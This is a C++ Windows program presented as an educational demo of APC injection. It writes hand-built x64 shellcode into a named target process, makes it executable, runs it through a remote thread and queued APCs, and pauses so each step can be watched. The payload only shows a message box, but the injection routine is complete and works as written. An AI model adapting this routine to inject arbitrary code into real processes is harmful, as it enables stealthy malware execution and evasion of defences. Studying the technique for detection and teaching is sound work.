#include <Windows.h>
#include <TlHelp32.h>
#include <Psapi.h>
#include <iostream>
#include <iomanip>
#include <string>

// Function to find a process ID by name
DWORD GetProcessIdByName(const char* processName) {
    DWORD pid = 0;
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    if (snapshot != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32 processEntry;
        processEntry.dwSize = sizeof(PROCESSENTRY32);

        if (Process32First(snapshot, &processEntry)) {
            do {
                if (_stricmp(processEntry.szExeFile, processName) == 0) {
                    pid = processEntry.th32ProcessID;
                    break;
                }
            } while (Process32Next(snapshot, &processEntry));
        }

        CloseHandle(snapshot);
    }

    return pid;
}

// Function to print memory information for educational monitoring
void PrintMemoryInfo(HANDLE hProcess, LPVOID address, SIZE_T size) {
    MEMORY_BASIC_INFORMATION memInfo;
    if (VirtualQueryEx(hProcess, address, &memInfo, sizeof(memInfo))) {
        std::cout << "=== Memory Region Information ===" << std::endl;
        std::cout << "Base Address: 0x" << std::hex << (UINT_PTR)memInfo.BaseAddress << std::dec << std::endl;
        std::cout << "Region Size: " << memInfo.RegionSize << " bytes" << std::endl;

        std::cout << "Protection: ";
        switch (memInfo.Protect) {
        case PAGE_NOACCESS: std::cout << "PAGE_NOACCESS"; break;
        case PAGE_READONLY: std::cout << "PAGE_READONLY"; break;
        case PAGE_READWRITE: std::cout << "PAGE_READWRITE"; break;
        case PAGE_WRITECOPY: std::cout << "PAGE_WRITECOPY"; break;
        case PAGE_EXECUTE: std::cout << "PAGE_EXECUTE"; break;
        case PAGE_EXECUTE_READ: std::cout << "PAGE_EXECUTE_READ"; break;
        case PAGE_EXECUTE_READWRITE: std::cout << "PAGE_EXECUTE_READWRITE"; break;
        case PAGE_EXECUTE_WRITECOPY: std::cout << "PAGE_EXECUTE_WRITECOPY"; break;
        default: std::cout << "0x" << std::hex << memInfo.Protect << std::dec; break;
        }
        std::cout << std::endl;

        std::cout << "State: ";
        switch (memInfo.State) {
        case MEM_COMMIT: std::cout << "MEM_COMMIT"; break;
        case MEM_RESERVE: std::cout << "MEM_RESERVE"; break;
        case MEM_FREE: std::cout << "MEM_FREE"; break;
        default: std::cout << "0x" << std::hex << memInfo.State << std::dec; break;
        }
        std::cout << std::endl;

        std::cout << "Type: ";
        switch (memInfo.Type) {
        case MEM_IMAGE: std::cout << "MEM_IMAGE"; break;
        case MEM_MAPPED: std::cout << "MEM_MAPPED"; break;
        case MEM_PRIVATE: std::cout << "MEM_PRIVATE"; break;
        default: std::cout << "0x" << std::hex << memInfo.Type << std::dec; break;
        }
        std::cout << std::endl;
    }
}

// Function to list all threads in a process
void ListProcessThreads(DWORD pid) {
    HANDLE hThreadSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hThreadSnap == INVALID_HANDLE_VALUE) {
        std::cout << "Failed to create thread snapshot!" << std::endl;
        return;
    }

    std::cout << "=== Process Threads ===" << std::endl;
    std::cout << std::left << std::setw(10) << "Thread ID" << std::setw(15) << "Base Priority" << std::endl;
    std::cout << "----------------------------------------" << std::endl;

    THREADENTRY32 te32;
    te32.dwSize = sizeof(THREADENTRY32);

    if (Thread32First(hThreadSnap, &te32)) {
        do {
            if (te32.th32OwnerProcessID == pid) {
                std::cout << std::left << std::setw(10) << te32.th32ThreadID
                    << std::setw(15) << te32.tpBasePri << std::endl;
            }
        } while (Thread32Next(hThreadSnap, &te32));
    }

    CloseHandle(hThreadSnap);
}

// Helper function for pause with message
void PauseExecution(const std::string& message) {
    std::cout << "\n[!] " << message << " (Press Enter to continue...)" << std::endl;
    std::cin.get();
}

// Helper to clear input buffer
void ClearInputBuffer() {
    // Clear cin buffer without using std::numeric_limits to avoid max() macro conflicts
    std::cin.clear();
    while (std::cin.get() != '\n');
}

int main(int argc, char* argv[]) {
    SetConsoleTitle("APC Injection Educational Demo");
    std::cout << "==================================================\n";
    std::cout << "           APC INJECTION EDUCATIONAL DEMO         \n";
    std::cout << "==================================================\n\n";

    // Get target process name
    std::string targetProcessName;
    if (argc < 2) {
        std::cout << "Enter target process name (e.g., notepad.exe): ";
        std::getline(std::cin, targetProcessName);
    }
    else {
        targetProcessName = argv[1];
    }

    std::cout << "[+] Target process: " << targetProcessName << std::endl;

    // Get process ID
    DWORD pid = GetProcessIdByName(targetProcessName.c_str());
    if (pid == 0) {
        std::cout << "[-] Process not found: " << targetProcessName << std::endl;
        std::cout << "[!] Please start the target process first and try again." << std::endl;
        PauseExecution("Exiting");
        return 1;
    }
    std::cout << "[+] Found process with ID: " << pid << std::endl;

    // Show initial process threads
    std::cout << "\n[*] Showing initial process threads..." << std::endl;
    ListProcessThreads(pid);
    PauseExecution("Check Process Hacker now to observe the initial state");

    // Open target process
    std::cout << "\n[*] Opening target process..." << std::endl;
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (hProcess == NULL) {
        std::cout << "[-] Failed to open process: " << GetLastError() << std::endl;
        PauseExecution("Exiting");
        return 1;
    }
    std::cout << "[+] Process opened successfully" << std::endl;

    // Get MessageBoxA address
    std::cout << "\n[*] Loading user32.dll to get MessageBoxA address..." << std::endl;
    HMODULE hUser32 = LoadLibraryA("user32.dll");
    if (hUser32 == NULL) {
        std::cout << "[-] Failed to load user32.dll: " << GetLastError() << std::endl;
        CloseHandle(hProcess);
        PauseExecution("Exiting");
        return 1;
    }

    FARPROC pMessageBoxA = GetProcAddress(hUser32, "MessageBoxA");
    if (pMessageBoxA == NULL) {
        std::cout << "[-] Failed to get MessageBoxA address: " << GetLastError() << std::endl;
        FreeLibrary(hUser32);
        CloseHandle(hProcess);
        PauseExecution("Exiting");
        return 1;
    }
    std::cout << "[+] Found MessageBoxA at: 0x" << std::hex << (UINT_PTR)pMessageBoxA << std::dec << std::endl;

    // Allocate memory for the strings in target process
    std::cout << "\n[*] Allocating memory for strings..." << std::endl;
    const char* text = "This process has been injected using APC! (Educational Demo)";
    SIZE_T textLen = strlen(text) + 1;
    LPVOID remoteText = VirtualAllocEx(hProcess, NULL, textLen, MEM_COMMIT, PAGE_READWRITE);
    if (remoteText == NULL) {
        std::cout << "[-] Failed to allocate memory for text: " << GetLastError() << std::endl;
        FreeLibrary(hUser32);
        CloseHandle(hProcess);
        PauseExecution("Exiting");
        return 1;
    }
    std::cout << "[+] Allocated memory for text at: 0x" << std::hex << (UINT_PTR)remoteText << std::dec << std::endl;
    PrintMemoryInfo(hProcess, remoteText, textLen);

    const char* caption = "APC Injection Educational Demo";
    SIZE_T captionLen = strlen(caption) + 1;
    LPVOID remoteCaption = VirtualAllocEx(hProcess, NULL, captionLen, MEM_COMMIT, PAGE_READWRITE);
    if (remoteCaption == NULL) {
        std::cout << "[-] Failed to allocate memory for caption: " << GetLastError() << std::endl;
        VirtualFreeEx(hProcess, remoteText, 0, MEM_RELEASE);
        FreeLibrary(hUser32);
        CloseHandle(hProcess);
        PauseExecution("Exiting");
        return 1;
    }
    std::cout << "[+] Allocated memory for caption at: 0x" << std::hex << (UINT_PTR)remoteCaption << std::dec << std::endl;
    PrintMemoryInfo(hProcess, remoteCaption, captionLen);

    PauseExecution("Check Process Hacker to see the allocated memory regions");

    // Write strings to target process
    std::cout << "\n[*] Writing strings to target process..." << std::endl;
    WriteProcessMemory(hProcess, remoteText, text, textLen, NULL);
    WriteProcessMemory(hProcess, remoteCaption, caption, captionLen, NULL);
    std::cout << "[+] Strings written successfully" << std::endl;

    // Create shellcode for MessageBox call
    std::cout << "\n[*] Creating shellcode for MessageBox call..." << std::endl;
    unsigned char shellcode[256] = { 0 };
    int pos = 0;

    // sub rsp, 28h
    shellcode[pos++] = 0x48;
    shellcode[pos++] = 0x83;
    shellcode[pos++] = 0xEC;
    shellcode[pos++] = 0x28;

    // xor rcx, rcx (hWnd = NULL)
    shellcode[pos++] = 0x48;
    shellcode[pos++] = 0x31;
    shellcode[pos++] = 0xC9;

    // mov rdx, text
    shellcode[pos++] = 0x48;
    shellcode[pos++] = 0xBA;
    *(UINT_PTR*)(&shellcode[pos]) = (UINT_PTR)remoteText;
    pos += sizeof(UINT_PTR);

    // mov r8, caption
    shellcode[pos++] = 0x49;
    shellcode[pos++] = 0xB8;
    *(UINT_PTR*)(&shellcode[pos]) = (UINT_PTR)remoteCaption;
    pos += sizeof(UINT_PTR);

    // xor r9, r9 (MB_OK)
    shellcode[pos++] = 0x4D;
    shellcode[pos++] = 0x31;
    shellcode[pos++] = 0xC9;

    // mov rax, MessageBoxA
    shellcode[pos++] = 0x48;
    shellcode[pos++] = 0xB8;
    *(UINT_PTR*)(&shellcode[pos]) = (UINT_PTR)pMessageBoxA;
    pos += sizeof(UINT_PTR);

    // call rax
    shellcode[pos++] = 0xFF;
    shellcode[pos++] = 0xD0;

    // add rsp, 28h
    shellcode[pos++] = 0x48;
    shellcode[pos++] = 0x83;
    shellcode[pos++] = 0xC4;
    shellcode[pos++] = 0x28;

    // ret
    shellcode[pos++] = 0xC3;

    std::cout << "[+] Shellcode created (" << pos << " bytes)" << std::endl;

    // Allocate memory for shellcode - using PAGE_READWRITE first
    std::cout << "\n[*] Allocating memory for shellcode..." << std::endl;
    LPVOID remoteCode = VirtualAllocEx(hProcess, NULL, pos, MEM_COMMIT, PAGE_READWRITE);
    if (remoteCode == NULL) {
        std::cout << "[-] Failed to allocate memory for shellcode: " << GetLastError() << std::endl;
        VirtualFreeEx(hProcess, remoteCaption, 0, MEM_RELEASE);
        VirtualFreeEx(hProcess, remoteText, 0, MEM_RELEASE);
        FreeLibrary(hUser32);
        CloseHandle(hProcess);
        PauseExecution("Exiting");
        return 1;
    }
    std::cout << "[+] Allocated memory for shellcode at: 0x" << std::hex << (UINT_PTR)remoteCode << std::dec << std::endl;
    PrintMemoryInfo(hProcess, remoteCode, pos);

    // Write shellcode to target process
    std::cout << "\n[*] Writing shellcode to target process..." << std::endl;
    if (!WriteProcessMemory(hProcess, remoteCode, shellcode, pos, NULL)) {
        std::cout << "[-] Failed to write shellcode: " << GetLastError() << std::endl;
        VirtualFreeEx(hProcess, remoteCode, 0, MEM_RELEASE);
        VirtualFreeEx(hProcess, remoteCaption, 0, MEM_RELEASE);
        VirtualFreeEx(hProcess, remoteText, 0, MEM_RELEASE);
        FreeLibrary(hUser32);
        CloseHandle(hProcess);
        PauseExecution("Exiting");
        return 1;
    }
    std::cout << "[+] Shellcode written successfully" << std::endl;

    // Change memory protection to make shellcode executable
    std::cout << "\n[*] Changing memory protection to EXECUTE_READ..." << std::endl;
    DWORD oldProtect;
    if (!VirtualProtectEx(hProcess, remoteCode, pos, PAGE_EXECUTE_READ, &oldProtect)) {
        std::cout << "[-] Failed to change memory protection: " << GetLastError() << std::endl;
        VirtualFreeEx(hProcess, remoteCode, 0, MEM_RELEASE);
        VirtualFreeEx(hProcess, remoteCaption, 0, MEM_RELEASE);
        VirtualFreeEx(hProcess, remoteText, 0, MEM_RELEASE);
        FreeLibrary(hUser32);
        CloseHandle(hProcess);
        PauseExecution("Exiting");
        return 1;
    }
    std::cout << "[+] Memory protection changed successfully" << std::endl;
    PrintMemoryInfo(hProcess, remoteCode, pos);

    PauseExecution("Check Process Hacker to see memory state before APC injection");

    // First test with direct thread creation
    std::cout << "\n[*] Testing shellcode with direct thread creation..." << std::endl;
    std::cout << "[!] This will execute the shellcode directly for testing" << std::endl;

    char choice;
    std::cout << "Run direct thread test? (y/n): ";
    std::cin >> choice;

    // Clear input buffer without using std::numeric_limits
    ClearInputBuffer();

    if (tolower(choice) == 'y') {
        HANDLE hDirectThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)remoteCode, NULL, 0, NULL);
        if (hDirectThread != NULL) {
            std::cout << "[+] Created direct thread to test shellcode" << std::endl;
            WaitForSingleObject(hDirectThread, 5000);
            CloseHandle(hDirectThread);
            std::cout << "[+] Direct injection test completed" << std::endl;
        }
        else {
            std::cout << "[-] Failed to create direct thread: " << GetLastError() << std::endl;
        }
    }

    // Now find threads and queue APCs
    std::cout << "\n[*] Finding process threads for APC injection..." << std::endl;
    HANDLE hThreadSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hThreadSnap == INVALID_HANDLE_VALUE) {
        std::cout << "[-] Failed to create thread snapshot: " << GetLastError() << std::endl;
        VirtualFreeEx(hProcess, remoteCode, 0, MEM_RELEASE);
        VirtualFreeEx(hProcess, remoteCaption, 0, MEM_RELEASE);
        VirtualFreeEx(hProcess, remoteText, 0, MEM_RELEASE);
        FreeLibrary(hUser32);
        CloseHandle(hProcess);
        PauseExecution("Exiting");
        return 1;
    }

    THREADENTRY32 te32;
    te32.dwSize = sizeof(THREADENTRY32);
    int apcCount = 0;

    std::cout << "[*] Listing available threads:" << std::endl;
    std::cout << std::left << std::setw(10) << "Thread ID" << std::setw(15) << "APC Status" << std::endl;
    std::cout << "----------------------------------------" << std::endl;

    if (Thread32First(hThreadSnap, &te32)) {
        do {
            if (te32.th32OwnerProcessID == pid) {
                HANDLE hThread = OpenThread(THREAD_SET_CONTEXT, FALSE, te32.th32ThreadID);
                if (hThread != NULL) {
                    bool apcStatus = false;

                    if (QueueUserAPC((PAPCFUNC)remoteCode, hThread, 0)) {
                        apcStatus = true;
                        apcCount++;
                    }

                    std::cout << std::left << std::setw(10) << te32.th32ThreadID
                        << std::setw(15) << (apcStatus ? "Queued" : "Failed") << std::endl;

                    CloseHandle(hThread);
                }
            }
        } while (Thread32Next(hThreadSnap, &te32));
    }

    CloseHandle(hThreadSnap);

    if (apcCount > 0) {
        std::cout << "\n[+] APCs queued to " << apcCount << " threads" << std::endl;
        std::cout << "[+] Interact with the application window to trigger APC execution" << std::endl;
        std::cout << "[!] Common ways to trigger APCs:" << std::endl;
        std::cout << "    - Click on the target application's window" << std::endl;
        std::cout << "    - Type into the target application" << std::endl;
        std::cout << "    - Resize or move the target application's window" << std::endl;
    }
    else {
        std::cout << "\n[-] Failed to queue APCs to any threads" << std::endl;
    }

    PauseExecution("Check Process Hacker to observe the final state");

    // Monitor cleanup
    std::cout << "\n[*] Performing cleanup..." << std::endl;

    std::cout << "[*] Freeing allocated memory..." << std::endl;
    VirtualFreeEx(hProcess, remoteCode, 0, MEM_RELEASE);
    VirtualFreeEx(hProcess, remoteCaption, 0, MEM_RELEASE);
    VirtualFreeEx(hProcess, remoteText, 0, MEM_RELEASE);

    std::cout << "[*] Closing handles..." << std::endl;
    FreeLibrary(hUser32);
    CloseHandle(hProcess);

    std::cout << "\n[+] Cleanup completed successfully" << std::endl;
    std::cout << "[+] APC injection demonstration completed" << std::endl;
    PauseExecution("Exiting program");

    return 0;
}